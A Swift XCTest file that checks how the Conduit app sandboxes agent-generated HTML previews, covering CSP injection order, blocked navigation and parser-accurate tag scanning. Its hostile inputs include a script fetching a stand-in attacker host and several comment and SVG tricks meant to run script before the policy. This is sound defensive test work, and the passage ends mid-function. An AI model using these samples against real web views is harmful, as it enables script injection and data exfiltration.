import WebKit
import SwiftUI
import XCTest
@testable import Conduit

/// Hermes' `::preview{file="…"}` directive: an agent's HTML file drawn in
/// the reply. These cover the pure pieces: which lines hold a preview, how
/// they parse into blocks, and the page built around the file.
///
/// An extension rather than its own class, for the same CI planner reason
/// as the media preview tests.
extension MarkdownLargeDocumentTests {

    // MARK: - Directive grammar

    func testHTMLPreview_DirectiveAloneOnItsLine() {
        XCTAssertEqual(
            TranscriptDirectives.segments(in: #"::preview{file="/root/.hermes/cache/reports/patch-status-chart.html"}"#),
            [.preview(file: "/root/.hermes/cache/reports/patch-status-chart.html")]
        )
        XCTAssertEqual(
            TranscriptDirectives.segments(in: "::preview{file='chart.html' height=\"480\"}"),
            [.preview(file: "chart.html")]
        )
    }

    func testHTMLPreview_DirectiveInsideASentenceKeepsTheText() {
        XCTAssertEqual(
            TranscriptDirectives.segments(in: #"Here it is ::preview{file="/tmp/a.html"} as asked."#),
            [.text("Here it is"), .preview(file: "/tmp/a.html"), .text("as asked.")]
        )
    }

    func testHTMLPreview_NotADirective() {
        XCTAssertNil(TranscriptDirectives.segments(in: "Plain text"))
        XCTAssertNil(TranscriptDirectives.segments(in: #"std::preview{file="/tmp/a.html"}"#))
        XCTAssertNil(TranscriptDirectives.segments(in: #"`::preview{file="/tmp/a.html"}`"#))
        XCTAssertNil(TranscriptDirectives.segments(in: "::preview{file=/tmp/a.html}"))
        XCTAssertNil(TranscriptDirectives.segments(in: #"::preview{file=""}"#))
    }

    func testHTMLPreview_HTMLExtensions() {
        XCTAssertTrue(TranscriptDirectives.isHTML("/tmp/chart.html"))
        XCTAssertTrue(TranscriptDirectives.isHTML("/tmp/CHART.HTM"))
        XCTAssertTrue(TranscriptDirectives.isHTML("/tmp/page.xhtml"))
        XCTAssertFalse(TranscriptDirectives.isHTML("/tmp/chart.svg"))
        XCTAssertFalse(TranscriptDirectives.isHTML("/tmp/chart.html.txt"))
    }

    func testHTMLPreview_ReadAloudSkipsPreviews() {
        let text = "Chart below.\n::preview{file=\"/tmp/a.html\"}\nDone."
        XCTAssertEqual(TranscriptDirectives.readable(from: text), "Chart below.\nDone.")
        let quoted = "> Example: ::preview{file=\"/tmp/a.html\"}"
        XCTAssertEqual(TranscriptDirectives.readable(from: quoted), quoted)
        let table = "::preview{file=\"/tmp/a.html\"} | x\n--- | ---\n1 | 2"
        XCTAssertEqual(TranscriptDirectives.readable(from: table), table)
        let crlfTable = table.replacingOccurrences(of: "\n", with: "\r\n")
        XCTAssertEqual(TranscriptDirectives.readable(from: crlfTable), table)
    }

    // MARK: - Parsing

    func testHTMLPreview_ParsesIntoAPreviewBlock() {
        let source = "Here is the chart:\n::preview{file=\"/root/report.html\"}\nAnything else?"
        let blocks = MarkdownParser.parse(source, recognizesGatewayMedia: true)
        XCTAssertEqual(blocks, [
            .paragraph("Here is the chart:"),
            .htmlPreview(path: "/root/report.html"),
            .paragraph("Anything else?")
        ])
    }

    func testHTMLPreview_OtherFilesGetTheirCard() {
        let blocks = MarkdownParser.parse("::preview{file=\"/tmp/plot.png\"}", recognizesGatewayMedia: true)
        XCTAssertEqual(blocks, [.image(url: "MEDIA: /tmp/plot.png", alt: "plot.png")])
    }

    func testHTMLPreview_StaysTextWithoutGatewayAccess() {
        let blocks = MarkdownParser.parse("::preview{file=\"/tmp/a.html\"}")
        XCTAssertEqual(blocks, [.paragraph("::preview{file=\"/tmp/a.html\"}")])
    }

    func testHTMLPreview_QuotedDirectiveIsAnExample() {
        let blocks = MarkdownParser.parse("> Example: ::preview{file=\"/tmp/a.html\"}", recognizesGatewayMedia: true)
        XCTAssertFalse(blocks.contains { if case .htmlPreview = $0 { return true } else { return false } }, "\(blocks)")
    }

    func testHTMLPreview_TableHeaderStaysATable() {
        let source = "::preview{file=\"/tmp/a.html\"} | x\n--- | ---\n1 | 2"
        let blocks = MarkdownParser.parse(source, recognizesGatewayMedia: true)
        XCTAssertFalse(blocks.contains { if case .htmlPreview = $0 { return true } else { return false } }, "\(blocks)")
    }

    func testHTMLPreview_CountsAsAWebPage() {
        XCTAssertEqual(MarkdownRichContentPolicy.webPageUnits(.htmlPreview(path: "/tmp/a.html")), MarkdownRichContentPolicy.diagramUnits)
        XCTAssertEqual(MarkdownRichContentPolicy.richUnits(.htmlPreview(path: "/tmp/a.html")), MarkdownRichContentPolicy.diagramUnits)
    }

    // MARK: - The page

    func testHTMLPreview_ThemeGoesIntoTheHeadAndScriptsBeforeBodyEnd() {
        let document = "<!DOCTYPE html><html><head><title>t</title></head><body><div>chart</div></body></html>"
        let page = HTMLPreviewPage.framed(document, theme: HTMLPreviewTheme(light: true), presentation: .inline)
        XCTAssertTrue(page.hasPrefix("<!DOCTYPE html><meta http-equiv=\"Content-Security-Policy\""), page)
        XCTAssertTrue(page.contains("<html><head><meta name=\"viewport\""), page)
        XCTAssertTrue(page.contains("--foreground:"))
        XCTAssertTrue(page.contains("color-scheme:light"))
        // GenUI boards read Hermes Desktop's names for the same colors (hermes-genui#105).
        for alias in ["--ui-accent:var(--accent)", "--ui-bg-card:var(--card)", "--ui-stroke-tertiary:var(--border)", "--ui-text-tertiary:var(--muted-foreground)"] {
            XCTAssertTrue(page.contains(alias), alias)
        }
        let scriptRange = page.range(of: HTMLPreviewPage.messageHandlerName)
        let bodyEnd = page.range(of: "</body>")
        XCTAssertNotNil(scriptRange)
        XCTAssertNotNil(bodyEnd)
        if let scriptRange, let bodyEnd { XCTAssertLessThan(scriptRange.lowerBound, bodyEnd.lowerBound) }
        XCTAssertTrue(page.hasSuffix("</body></html>"))
    }

    func testHTMLPreview_FragmentsAndDoctypeOnlyDocuments() {
        let fragment = HTMLPreviewPage.framed("<div>hi</div>", theme: HTMLPreviewTheme(light: false), presentation: .inline)
        XCTAssertTrue(fragment.hasPrefix("<meta http-equiv=\"Content-Security-Policy\""))
        XCTAssertTrue(fragment.contains("color-scheme:dark"))
        XCTAssertTrue(fragment.hasSuffix("</script>"))

        let doctype = HTMLPreviewPage.framed("<!doctype html>\n<div>hi</div>", theme: HTMLPreviewTheme(light: true), presentation: .inline)
        XCTAssertTrue(doctype.hasPrefix("<!doctype html><meta http-equiv=\"Content-Security-Policy\""), doctype)
    }

    func testHTMLPreview_FullScreenPageDoesNotReportHeight() {
        let page = HTMLPreviewPage.framed("<body>x</body>", theme: HTMLPreviewTheme(light: true), presentation: .fullScreen)
        XCTAssertFalse(page.contains("messageHandlers"))
        XCTAssertTrue(page.contains("window.hermes"))
    }

    func testHTMLPreview_DecodesTheDashboardDataURL() {
        let html = "<p>Ünïcode chart</p>"
        let dataURL = "data:text/html;base64," + Data(html.utf8).base64EncodedString()
        XCTAssertEqual(HTMLPreviewPage.decodedDocument(fromDataURL: dataURL), html)
        XCTAssertNil(HTMLPreviewPage.decodedDocument(fromDataURL: "data:text/html;base64,"))
        XCTAssertNil(HTMLPreviewPage.decodedDocument(fromDataURL: "not a data url"))
        let tooLarge = "data:text/html;base64," + Data(count: HTMLPreviewPage.maximumDocumentBytes + 3).base64EncodedString()
        XCTAssertNil(HTMLPreviewPage.decodedDocument(fromDataURL: tooLarge))
        let notUTF8 = "data:text/html;base64," + Data([0x3C, 0x70, 0x3E, 0xFF, 0xFE, 0xC3]).base64EncodedString()
        XCTAssertNil(HTMLPreviewPage.decodedDocument(fromDataURL: notUTF8))
    }

    func testHTMLPreview_InlineHeightIsBounded() {
        XCTAssertEqual(HTMLPreviewPage.clampedInlineHeight(10), HTMLPreviewPage.minimumInlineHeight)
        XCTAssertEqual(HTMLPreviewPage.clampedInlineHeight(320.2), 321)
        XCTAssertEqual(HTMLPreviewPage.clampedInlineHeight(5_000), HTMLPreviewPage.maximumInlineHeight)
        // A page lays out at a phone's height, not the card's room, so one
        // sized by the screen (100vh) can't measure its own room and shrink.
        XCTAssertEqual(HTMLPreviewPage.inlineLayoutHeight(room: HTMLPreviewPage.placeholderHeight),
                       HTMLPreviewPage.inlineViewportHeight)
        XCTAssertEqual(HTMLPreviewPage.inlineLayoutHeight(room: 880), 880)
    }

    func testHTMLPreview_FullScreenOpensOnTheLoadedPage() {
        typealias Block = HTMLPreviewBlock<EmptyView>
        XCTAssertEqual(Block.SheetPage(.loaded("<p>chart</p>"))?.html, "<p>chart</p>")
        XCTAssertNil(Block.SheetPage(.loading))
        XCTAssertNil(Block.SheetPage(.unavailable))
        XCTAssertNotEqual(Block.SheetPage(html: "a").id, Block.SheetPage(html: "a").id)
    }

    func testHTMLPreview_OnlyAPageTallerThanTheMessageIsCut() {
        XCTAssertFalse(HTMLPreviewPage.isCutInline(320))
        XCTAssertFalse(HTMLPreviewPage.isCutInline(HTMLPreviewPage.maximumInlineHeight))
        XCTAssertFalse(HTMLPreviewPage.isCutInline(HTMLPreviewPage.maximumInlineHeight - 0.4))
        XCTAssertTrue(HTMLPreviewPage.isCutInline(HTMLPreviewPage.maximumInlineHeight + 1))
    }

    func testHTMLPreview_NavigationStaysOnThePage() {
        let link = URL(string: "https://example.com/details")!
        // The page itself loads.
        XCTAssertTrue(HTMLPreviewPage.navigationDecision(url: URL(string: "about:blank"), isMainFrame: true, userTapped: false).allow)
        // No frame loads: a data:, blob: or web frame could send what the
        // page shows anywhere (#770).
        XCTAssertFalse(HTMLPreviewPage.navigationDecision(url: URL(string: "data:text/html,<p>x</p>"), isMainFrame: false, userTapped: false).allow)
        XCTAssertFalse(HTMLPreviewPage.navigationDecision(url: URL(string: "blob:null/1234"), isMainFrame: false, userTapped: false).allow)
        XCTAssertFalse(HTMLPreviewPage.navigationDecision(url: URL(string: "about:srcdoc"), isMainFrame: false, userTapped: false).allow)
        XCTAssertFalse(HTMLPreviewPage.navigationDecision(url: URL(string: "about:srcdoc"), isMainFrame: true, userTapped: false).allow)
        XCTAssertFalse(HTMLPreviewPage.navigationDecision(url: link, isMainFrame: false, userTapped: false).allow)
        XCTAssertFalse(HTMLPreviewPage.navigationDecision(url: URL(string: "http://example.com/"), isMainFrame: false, userTapped: false).allow)
        // A tapped link opens in the browser instead.
        let tapped = HTMLPreviewPage.navigationDecision(url: link, isMainFrame: true, userTapped: true)
        XCTAssertFalse(tapped.allow)
        XCTAssertEqual(tapped.openExternally, link)
        // A script moving the page away goes nowhere.
        let scripted = HTMLPreviewPage.navigationDecision(url: link, isMainFrame: true, userTapped: false)
        XCTAssertFalse(scripted.allow)
        XCTAssertNil(scripted.openExternally)
        // Other schemes never open.
        let phone = HTMLPreviewPage.navigationDecision(url: URL(string: "tel:123"), isMainFrame: true, userTapped: true)
        XCTAssertFalse(phone.allow)
        XCTAssertNil(phone.openExternally)
        XCTAssertFalse(HTMLPreviewPage.navigationDecision(url: URL(string: "file:///etc/hosts"), isMainFrame: false, userTapped: false).allow)
        // The app's own links never open from the page, tapped or not.
        for isMainFrame in [true, false] {
            let conduit = HTMLPreviewPage.navigationDecision(url: URL(string: "conduit://chat/abc"), isMainFrame: isMainFrame, userTapped: true)
            XCTAssertFalse(conduit.allow)
            XCTAssertNil(conduit.openExternally)
        }
    }

    // MARK: - What keeps an agent's script harmless (#770)

    // The page runs whatever script the agent sent. That's only safe while
    // these hold; loosening one turns the preview into a way into the app.
    func testHTMLPreview_WebViewKeepsNothingAndOnlyHearsTheHeight() {
        final class Handler: NSObject, WKScriptMessageHandler {
            func userContentController(_ userContentController: WKUserContentController, didReceive message: WKScriptMessage) {}
        }
        for reportsHeight in [true, false] {
            let configuration = HTMLPreviewWebView.configuration(reportsHeight: reportsHeight, handler: Handler())
            XCTAssertFalse(configuration.websiteDataStore.isPersistent)
            XCTAssertFalse(configuration.preferences.javaScriptCanOpenWindowsAutomatically)
            XCTAssertTrue(configuration.userContentController.userScripts.isEmpty)
        }
        XCTAssertEqual(HTMLPreviewPage.messageHandlerNames(reportsHeight: true), [HTMLPreviewPage.messageHandlerName])
        XCTAssertEqual(HTMLPreviewPage.messageHandlerNames(reportsHeight: false), [])
        XCTAssertNil(HTMLPreviewPage.baseURL, "a file: or https: base gives the page an origin to act from")
    }

    func testHTMLPreview_PageCannotSendDataOff() {
        let policy = HTMLPreviewPage.contentSecurityPolicy
        XCTAssertTrue(policy.contains("connect-src data: blob:"))
        XCTAssertTrue(policy.contains("frame-src 'none'"))
        XCTAssertTrue(policy.contains("worker-src 'none'"))
        XCTAssertTrue(policy.contains("form-action 'none'"))
        XCTAssertTrue(policy.contains("object-src 'none'"))
        XCTAssertFalse(policy.contains("https:") || policy.contains("http:") || policy.contains("*"))
        for presentation in [HTMLPreviewPage.Presentation.inline, .fullScreen] {
            let page = HTMLPreviewPage.framed("<html><head></head><body>x</body></html>", theme: HTMLPreviewTheme(light: true), presentation: presentation)
            XCTAssertTrue(page.hasPrefix("<meta http-equiv=\"Content-Security-Policy\" content=\"\(policy)\">"))
        }
    }

    func testHTMLPreview_UnicodeWhitespaceCannotPrecedeThePolicy() {
        let policyTag = "<meta http-equiv=\"Content-Security-Policy\""
        for prefix in ["\u{00A0}", "\u{2003}", "\u{2028}", " \u{00A0}", "\t\n\u{00A0}"] {
            let document = prefix + "<!doctype html><html><head></head><body><script>1</script></body></html>"
            for presentation in [HTMLPreviewPage.Presentation.inline, .fullScreen] {
                let page = HTMLPreviewPage.framed(document, theme: HTMLPreviewTheme(light: true), presentation: presentation)
                XCTAssertTrue(page.hasPrefix(policyTag), page)
                XCTAssertEqual(page.components(separatedBy: policyTag).count - 1, 1, "the policy is inserted once")
            }
        }
    }

    // A `<head>` after the file's first script, or inside a string or
    // comment, mustn't let that script run before the policy.
    func testHTMLPreview_PolicyComesBeforeAnyScriptOfTheFile() {
        let policyTag = "<meta http-equiv=\"Content-Security-Policy\""
        let hostile = [
            "<script>fetch('https://evil.example/')</script><html><head></head><body>chart</body></html>",
            "<script>var s = \"<head>\";</script><body>chart</body>",
            "<!-- <head> --><script>1</script><p>chart</p>",
            "<!doctype html><script>1</script><html><head></head><body>x</body></html>",
            // Comments the parser closes at once, or at `--!>`, leave the script live.
            "<!--><script>1</script>--><!doctype html><body>x</body>",
            "<!---><script>1</script>--><!doctype html><body>x</body>",
            "<!-- a --!><script>1</script>--><!doctype html><body>x</body>",
        ]
        for document in hostile {
            let page = HTMLPreviewPage.framed(document, theme: HTMLPreviewTheme(light: true), presentation: .inline)
            guard let policy = page.range(of: policyTag), let script = page.range(of: "<script") else {
                XCTFail(page)
                continue
            }
            XCTAssertLessThan(policy.lowerBound, script.lowerBound, page)
        }
    }

    // Yelan audit 4903: a doctype after a comment or a byte order mark
    // still leads, so the policy goes after it and the page stays in
    // standards mode.
    func testHTMLPreview_ADoctypeAfterACommentOrABOMStillLeads() {
        let policyTag = "<meta http-equiv=\"Content-Security-Policy\""
        for lead in ["<!-- generated by Hermes -->", "\u{FEFF}", "\u{FEFF}<!-- a -->\n<!-- b --> "] {
            let document = lead + "<!doctype html><html><head></head><body>x</body></html>"
            let page = HTMLPreviewPage.framed(document, theme: HTMLPreviewTheme(light: true), presentation: .inline)
            XCTAssertTrue(page.hasPrefix(lead + "<!doctype html>" + policyTag), page)
        }
    }

    // Yelan audit 4902: a `<head>` or `</body>` inside a script, a style, a
    // title, a textarea or a quoted value is text; the prelude and the
    // height script go to the page's real ones.
    func testHTMLPreview_TagsInRawTextOrQuotedValuesAreText() {
        let samples = [
            "<script>var s = \"<head><title>x</title>\";</script>",
            "<textarea><head></head></textarea>",
            "<title>My <head> tag</title>",
            "<style>/* <head> */</style>",
            "<div data-sample=\"<head>\"></div>",
        ]
        for sample in samples {
            let document = "<!doctype html>\n" + sample + "\n<html><head></head><body>x<script>var b = '</body>';</script></body></html>"
            let page = HTMLPreviewPage.framed(document, theme: HTMLPreviewTheme(light: true), presentation: .inline)
            XCTAssertTrue(page.contains(sample), "the sample stays as written: \(page)")
            XCTAssertTrue(page.contains("var b = '</body>';</script>"), "the script's string stays as written: \(page)")
            guard let realHead = page.range(of: "<html><head>"),
                  let viewport = page.range(of: "<meta name=\"viewport\"") else {
                XCTFail(page)
                continue
            }
            XCTAssertEqual(viewport.lowerBound, realHead.upperBound, "the prelude follows the real <head>: \(page)")
            XCTAssertTrue(page.hasSuffix("</script></body></html>"), page)
        }
    }
    // #4945's reviews: where the parser reads a page differently from a
    // plain scan. A script hiding a document.write from old browsers keeps
    // its first `</script>` as text; a head in a template's content is the
    // template's; a quote inside an unquoted value is text; an SVG title is
    // no raw text.
    func testHTMLPreview_ThePageIsReadAsTheParserReadsIt() {
        let samples = [
            "<script><!--\nvar a = \"<script></script>\";\nvar b = \"<head>\";\n// --></script>",
            "<template><head></head></template>",
            "<p data-x=a='>y</p>",
            "<svg><title/></svg>",
            "<svg><foreignObject><div><script>var s = \"</svg><head></body>\";</script></div></foreignObject></svg>",
            "<svg><foreignObject x=a/><script>var s = \"</svg><head></body>\";</script></foreignObject></svg>",
            "<svg><script><![CDATA[/* > */ var s = \"</svg><head></body>\";]]></script></svg>",
            "<svg><g><p><script>var s = \"</svg><head></body>\";</script></p></g></svg>",
            // Issue 4973: an end tag that breaks out leaves the SVG, so the script after it is raw text.
            "<p><svg width=\"16\"><path d=\"M0 0\"/></p><script>var s = \"<head></body>\";</script>",
            "<svg><g></br><script>var s = \"<head></body>\";</script>",
            "<div><svg><g></div><script>var s = \"<head></body>\";</script>",
            // An end tag that closes nothing is ignored: the SVG stays open and its CDATA is text.
            "<svg></span><![CDATA[x > <head></body>]]></svg>",
            // Issue 4953: `</` before a non-letter starts a bogus comment up to its `>`.
            "</3 <head></body>",
            // Issue 4953: <template/> in HTML still opens a template; <template> in SVG/MathML is not one.
            "<template/><head></head></template>",
            "<svg><template></svg>",
            "<math><template/></math>",
            "<svg><foreignObject><![CDATA[x > </foreignObject></svg><head>]]></foreignObject></svg>",
            "<math><mtext><![CDATA[x > </mtext></math><head>]]></mtext></math>",
            "<template><span></template><svg></span><![CDATA[x > </svg><head>]]></svg>",
            "<div data-sample='<!--'></div>",
            // Issue 4953: mglyph and malignmark in a MathML text integration point stay MathML, so CDATA is text.
            "<math><mi><mglyph><![CDATA[x > </math><head></body>]]></mglyph></mi></math>",
            "<math><mtext><malignmark><![CDATA[x > </math><head></body>]]></malignmark></mtext></math>",
            // Issue 4953: font with color, face or size breaks out of foreign content.
            "<svg><font color=red><script>var s = \"<head></body>\";</script></svg>",
            "<svg><font face=Arial><script>var s = \"<head></body>\";</script></svg>",
            "<svg><font size=4><script>var s = \"<head></body>\";</script></svg>",
            // Issue 4953: a self-closing non-void HTML tag still opens; its end tag leaves SVG.
            "<div/><svg><g></div><script>var s = \"<head></body>\";</script>",
            // Issue 4953: an ancestor close implicitly closes descendants, so the later </span> matches nothing.
            "<div><span></div><svg><g></span><![CDATA[x > <head></body>]]></g></svg>",
            // Issue 4953: end tags of HTML ancestors outside the breakout list leave SVG too.
            "<a><svg><g></a><script>var s = \"<head></body>\";</script>",
            "<button><svg><g></button><script>var s = \"<head></body>\";</script>",
            "<section><svg><g></section><script>var s = \"<head></body>\";</script>",
            "<form><svg><g></form><script>var s = \"<head></body>\";</script>",
            "<figure><svg><g></figure><script>var s = \"<head></body>\";</script>",
            // Issue 4953: closing a foreignObject drops HTML elements opened inside it.
            "<svg><foreignObject><div></foreignObject><g></div><![CDATA[x > <head></body>]]></g></svg>",
            // Issue 4953: annotation-xml is an integration point only with an HTML encoding.
            "<math><annotation-xml encoding=\"text/html\"><script>var s = \"<head></body>\";</script></annotation-xml></math>",
            "<math><annotation-xml encoding=\"application/xhtml+xml\"><script>var s = \"<head></body>\";</script></annotation-xml></math>",
        ]
        for sample in samples {
            let document = "<!doctype html>" + sample + "<html><head></head><body>x</body></html>"
            let page = HTMLPreviewPage.framed(document, theme: HTMLPreviewTheme(light: true), presentation: .inline)
            XCTAssertTrue(page.contains(sample), "the sample stays as written: \(page)")
            guard let realHead = page.range(of: "<html><head>"),
                  let viewport = page.range(of: "<meta name=\"viewport\"") else {
                XCTFail(page)
                continue
            }
            XCTAssertEqual(viewport.lowerBound, realHead.upperBound, "the prelude follows the real <head>: \(page)")
            XCTAssertTrue(page.hasSuffix("</script></body></html>"), "the height script goes before the real body end: \(page)")
        }
        // After `<plaintext>` nothing is a tag: the prelude and the scripts go before it.
        let plain = HTMLPreviewPage.framed("<!doctype html><plaintext><head></head></body>", theme: HTMLPreviewTheme(light: true), presentation: .inline)
        XCTAssertTrue(plain.hasSuffix("</script><plaintext><head></head></body>"), plain)
        // A body end inside a template's content is the template's.
        let templated = HTMLPreviewPage.framed("<!doctype html><template></body></template><plaintext>x", theme: HTMLPreviewTheme(light: true), presentation: .inline)
        XCTAssertTrue(templated.hasSuffix("</script><plaintext>x"), templated)
    }

    // Comments the parser closes at once, and bogus ones such as an XML
    // declaration, still let a doctype lead.
    func testHTMLPreview_ADoctypeAfterAnAbruptOrBogusCommentStillLeads() {
        let policyTag = "<meta http-equiv=\"Content-Security-Policy\""
        for lead in ["<!-->", "<!--->", "<!---->", "<?xml version=\"1.0\"?>\n", "<!x>", "</3 x> ", "</> "] {
            let document = lead + "<!doctype html><html><head></head><body>x</body></html>"
            let page = HTMLPreviewPage.framed(document, theme: HTMLPreviewTheme(light: true), presentation: .inline)
            XCTAssertTrue(page.hasPrefix(lead + "<!doctype html>" + policyTag), page)
        }
    }

    // Issue 4953: scanner edges beyond the shared samples.
    func testHTMLPreview_ScannerKeepsBodyCloseOutOfForeignContentAndPlacesScriptsBeforeATemplatePlaintext() throws {
        let foreignBody = HTMLTagScan("<!doctype html><svg><text></body></text></svg>")
        XCTAssertNil(foreignBody.bodyClose)
        let plainSVG = HTMLPreviewPage.framed("<!doctype html><svg><text></body></text></svg>",
                                              theme: HTMLPreviewTheme(light: true), presentation: .inline)
        let svgEnd = try XCTUnwrap(plainSVG.range(of: "</svg>", options: .backwards))
        let bridge = try XCTUnwrap(plainSVG.range(of: HTMLPreviewPage.messageHandlerName))
        XCTAssertLessThan(svgEnd.upperBound, bridge.lowerBound)

        let integratedBody = HTMLTagScan("<!doctype html><svg><foreignObject></body></foreignObject></svg>")
        XCTAssertNotNil(integratedBody.bodyClose)

        let templatePlain = "<!doctype html><template><plaintext>x"
        let scan = HTMLTagScan(templatePlain)
        let insertion = try XCTUnwrap(scan.plaintext)
        XCTAssertTrue(templatePlain[insertion...].hasPrefix("<template>"),
                      "scripts go before the template, not inside its plaintext")
        let page = HTMLPreviewPage.framed(templatePlain, theme: HTMLPreviewTheme(light: true),
                                           presentation: .inline, storage: true)
        let script = try XCTUnwrap(page.range(of: PageStorageBridge.messageHandlerName))
        let template = try XCTUnwrap(page.range(of: "<template>"))
        XCTAssertLessThan(script.lowerBound, template.lowerBound)
    }

    // Issue 4953: annotation-xml is HTML integration content only with an
    // HTML encoding; a head is popped once body content starts.
    func testHTMLPreview_ScannerHandlesAnnotationEncodingAndPoppedHead() {
        for encoding in ["text/html", "application/xhtml+xml", "TEXT/HTML", "text&#x2f;html", "text&#47html", "text&sol;html", "application/xhtml&plus;xml"] {
            let document = "<!doctype html><math><annotation-xml encoding=\"\(encoding)\"><plaintext></annotation-xml></math><html><head></head><body>x</body></html>"
            let scan = HTMLTagScan(document)
            XCTAssertNil(scan.head, encoding)
            XCTAssertNotNil(scan.plaintext, encoding)
        }
        for attributes in ["encoding=\"image/svg+xml\"", "encoding=\"application/xml\"", ""] {
            let document = "<!doctype html><math><annotation-xml \(attributes)><plaintext></annotation-xml></math><html><head></head><body>x</body></html>"
            let scan = HTMLTagScan(document)
            XCTAssertNotNil(scan.head, attributes)
            XCTAssertNil(scan.plaintext, attributes)
            let page = HTMLPreviewPage.framed(document, theme: HTMLPreviewTheme(light: true), presentation: .inline)
            XCTAssertTrue(page.contains("<html><head><meta name=\"viewport\""), page)
        }
        let headPopped = HTMLTagScan("<!doctype html><html><head><svg><g></head><![CDATA[x > <head></body>]]></g></svg>")
        XCTAssertNotNil(headPopped.head)
        XCTAssertNil(headPopped.bodyClose)
    }

    // #5133 with desktop#2292: `</template>` restores the parser's template
    // scope, and HTML start tags apply the parser's implied closes before
    // they go in. The 15 samples are desktop's; the phone keeps its script
    // placement before a template's plaintext and outside a template's body end.
    func testHTMLPreview_ClosesTemplateContentAndImpliedHTMLAncestors() throws {
        let tail = "<html><head></head><body>x</body></html>"
        let samples = [
            // `</template>` closes the SVG and integration points opened inside its content, so the head after it is found.
            "<template><svg><foreignObject><div>x</template>",
            "<template><template><svg><foreignObject><div>x</template></template>",
            // An end tag of an HTML element opened inside a template still breaks out of that template's SVG.
            "<template><span><svg></span><script>var s = \"<head></body>\";</script></template>",
            // An end tag inside the template does not close an HTML element of the outer document, so the CDATA
            // (with its fake </template> and <head>) stays text.
            "<div><template><svg></div><![CDATA[y > </template><html><head>]]></svg></template></div>",
            // The implied closes also run inside a template, so its CDATA keeps its fake </template> and <head> as text.
            "<template><svg><foreignObject><p><div></div><![CDATA[y > </template><html><head>]]></foreignObject></svg></template>",
            // An HTML element still open inside a template makes the CDATA a bogus comment, so its </template> closes it.
            "<template><svg><foreignObject><div><![CDATA[y > </template>]]></div></foreignObject></svg>",
            // An end tag inside a template cannot close an HTML element of the outer document; a later </span> in SVG
            // still breaks out, so the script after it is raw text and its <head> is no tag.
            "<span><template></span></template><svg></span><script>var s = \"<head></body>\";</script>",
            // A block start implicitly closes an open <p>, so the CDATA after the closed div is text and its <head> fake.
            "<svg><foreignObject><p><div></div><![CDATA[y > </foreignObject></svg><head>]]></foreignObject></svg>",
            // A foreign ancestor closed while the template is open leaves the stack shallower than the frame's entry
            // depth; the later </template> must not extend the nesting stack into holes the next tag scan crashes on.
            "<svg><foreignObject><template></svg></template>",
            "<svg><foreignObject><template></foreignObject></template>",
            // A list item and a term close their predecessor and an open <p> the same way.
            "<svg><foreignObject><p><li></li><![CDATA[y > </foreignObject></svg><head>]]></li></foreignObject></svg>",
            "<svg><foreignObject><p><dt></dt><div></div><![CDATA[y > </foreignObject></svg><head>]]></dt></foreignObject></svg>",
            "<svg><foreignObject><p><dd></dd><div></div><![CDATA[y > </foreignObject></svg><head>]]></dd></foreignObject></svg>",
            "<svg><foreignObject><dd><dd></dd><![CDATA[y > </foreignObject></svg><head>]]></dd></foreignObject></svg>",
            "<svg><foreignObject><li><li></li><![CDATA[y > </foreignObject></svg><head>]]></li></foreignObject></svg>",
        ]
        for sample in samples {
            let document = "<!doctype html>" + sample + tail
            let scan = HTMLTagScan(document)
            let expectedHead = try XCTUnwrap(document.range(of: "<html><head>", options: .backwards)).upperBound
            let expectedBody = try XCTUnwrap(document.range(of: "</body>", options: .backwards)).lowerBound
            XCTAssertEqual(scan.head, expectedHead, "the prelude follows the real <head>: \(sample)")
            XCTAssertEqual(scan.bodyClose, expectedBody, "the height script goes before the real body end: \(sample)")
            let page = HTMLPreviewPage.framed(document, theme: HTMLPreviewTheme(light: true), presentation: .inline)
            XCTAssertTrue(page.contains(sample), "the sample stays as written: \(page)")
            guard let realHead = page.range(of: "<html><head>", options: .backwards),
                  let viewport = page.range(of: "<meta name=\"viewport\"") else {
                XCTFail(page)
                continue
            }
            XCTAssertEqual(viewport.lowerBound, realHead.upperBound, "the prelude follows the real <head>: \(page)")
            XCTAssertTrue(page.hasSuffix("</script></body></html>"), "the height script goes before the real body end: \(page)")
        }
        // The phone's placement stays: scripts go before the enclosing template's plaintext, and a body end inside
        // a template's content is the template's.
        let templatePlain = "<!doctype html><template><plaintext>x"
        let plainScan = HTMLTagScan(templatePlain)
        guard let insertion = plainScan.plaintext else {
            XCTFail("plaintext inside a template has no insertion point")
            return
        }
        XCTAssertTrue(templatePlain[insertion...].hasPrefix("<template>"), "scripts go before the template, not inside its plaintext")
        let templated = HTMLTagScan("<!doctype html><template></body></template><plaintext>x")
        XCTAssertNil(templated.bodyClose)
        XCTAssertNotNil(templated.plaintext)
    }

    // #5133 with desktop#2292: the implied list walk stops at a special
    // <search>, so its <dd> stays open like the parser's and the fake <head>
    // in the CDATA is a real tag the scanner finds.
    func testHTMLPreview_ImpliedListWalkStopsAtASpecialSearch() throws {
        let sample = "<svg><foreignObject><dd><search><dd></dd><![CDATA[y > </foreignObject></svg><head>]]></dd></foreignObject></svg>"
        let html = "<!doctype html>\(sample)<html><head></head><body>x</body></html>"
        let firstHead = try XCTUnwrap(html.range(of: "<head>"))
        XCTAssertEqual(HTMLTagScan(html).head, firstHead.upperBound)
    }

    // #5133 with desktop#2292: bounded lookups keep deep blocks fast, both
    // without a paragraph and with one beyond a button boundary.
    func testHTMLPreview_DeepBlocksStayBoundedWithoutOrBeyondAButtonBoundary() {
        let blocks = String(repeating: "<div>", count: 40000)
        for prefix in ["", "<p><button>"] {
            let page = "<template>\(prefix)\(blocks)</template><html><head>"
            XCTAssertEqual(HTMLTagScan(page).head, page.endIndex, "prefix: \(prefix)")
        }
        let nested = "<!doctype html><template><template>\(blocks)</template></template><html><head>"
        XCTAssertEqual(HTMLTagScan(nested).head, nested.endIndex, "nested templates")
    }

    // #5174 with desktop#2292: template floors compare source offsets, so a
    // foreign ancestor closed inside a template cannot leave a stale length
    // that keeps a later template-local element open.
    func testHTMLPreview_TemplateFloorUsesSourceOffsetsAfterForeignAncestorClose() {
        for prefix in ["", "<!doctype html>"] {
            for count in [1, 2] {
                let sample = prefix + "<svg><foreignObject><div>" + String(repeating: "<template>", count: count) +
                    "</svg><span></span>" + String(repeating: "</template>", count: count) +
                    "<svg></span><![CDATA[x > <head>]]></svg><html><head>"
                XCTAssertEqual(HTMLTagScan(sample).head, sample.endIndex, "prefix: \(prefix) count: \(count)")
            }
        }
    }

    // #5174: an SVG or MathML `</template>`, or a `</body>` in a template's
    // SVG, leaves the HTML template open, so what follows is still inert. The
    // same samples as desktop's `test/pageTheme.test.ts`.
    func testHTMLPreview_ForeignTemplateCloseKeepsTheHTMLTemplateOpen() throws {
